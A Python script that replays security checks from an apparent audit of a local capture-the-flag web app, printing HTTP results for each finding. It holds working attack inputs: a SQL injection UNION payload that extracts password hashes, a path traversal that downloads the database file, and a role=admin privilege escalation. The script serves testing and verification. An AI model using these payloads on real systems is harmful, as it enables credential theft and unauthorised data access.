"""Replay the browser checks from docs/04 section 3 and print what came back.

Usage: python scripts/manual_checks.py http://127.0.0.1:5001
Run it against a fresh local copy (delete instance/cyberrange.sqlite first).
It only helps you compare with what you see in the browser, it does not replace doing the check by hand.
"""
import re, sys
import requests

BASE = sys.argv[1].rstrip("/")
PW = {"maya": "MayaPass!2026", "omar": "OmarPass!2026"}


def csrf(s, page):
    m = re.search(r'name=csrf_token value="([^"]+)"', s.get(BASE + page).text)
    return m.group(1) if m else ""


def login(user):
    s = requests.Session()
    s.post(BASE + "/login", data={"identity": user, "password": PW[user], "csrf_token": csrf(s, "/login")})
    return s


def show(fid, what, result):
    print(f"{fid} | {what}\n     -> {result}")


# F03 change own role from the profile form, then open /manage
s = login("maya")
prof = s.get(BASE + "/profile").text
has_role_box = 'name="role"' in prof or "name=role" in prof
s.post(BASE + "/profile", data={"email": "maya@cyberrange.local", "role": "admin", "csrf_token": csrf(s, "/profile")})
r = s.get(BASE + "/manage", allow_redirects=False)
show("F03", "maya posts role=admin on /profile, then opens /manage",
     f"role box on profile page: {has_role_box}; /manage -> HTTP {r.status_code}")

# F02 UNION query in search
s = login("maya")
r = s.get(BASE + "/search", params={"q": "zzz%' UNION SELECT id,password_hash,email,0 FROM users --"})
hashes = re.findall(r"(?:scrypt|pbkdf2)[^<\s]{0,25}", r.text)
show("F02", "maya opens /search?q=zzz%' UNION SELECT id,password_hash,email,0 FROM users --",
     f"HTTP {r.status_code}; password hashes in page: {len(hashes)}" )

# F05 challenge API fields
r = s.get(BASE + "/api/challenge/1")
keys = sorted(r.json().keys()) if r.headers.get("content-type", "").startswith("application/json") else []
show("F05", "maya opens /api/challenge/1", f"HTTP {r.status_code}; keys: {', '.join(keys)}; flag_hash present: {'flag_hash' in keys}")

# F07 same correct flag three times
for _ in range(3):
    s.post(BASE + "/submit/1", data={"flag": "flag{cookie_crumbs}", "csrf_token": csrf(s, "/challenge/1")})
score = re.findall(r"NullPointers</td><td>(\d+)", s.get(BASE + "/leaderboard/1").text)
show("F07", "maya submits flag{cookie_crumbs} on challenge 1 three times, opens /leaderboard/1", f"NullPointers score: {score}")

# F06 another team's activity
o = login("omar")
r = o.get(BASE + "/api/team/1/activity", allow_redirects=False)
flags = re.findall(r"flag\{[^}]*\}", r.text) if r.status_code == 200 else []
show("F06", "omar (other team) opens /api/team/1/activity after maya's submits", f"HTTP {r.status_code}; flag text in response: {sorted(set(flags))}")

# F08 draft challenge
r = s.get(BASE + "/challenge/3", allow_redirects=False)
show("F08", "maya opens /challenge/3 (unpublished)", f"HTTP {r.status_code}")

# F04 path traversal in the download route
r = s.get(BASE + "/challenge-file/..%2fcyberrange.sqlite", allow_redirects=False)
show("F04", "maya opens /challenge-file/..%2fcyberrange.sqlite",
     f"HTTP {r.status_code}; file starts with SQLite header: {r.content.startswith(b'SQLite format')}")
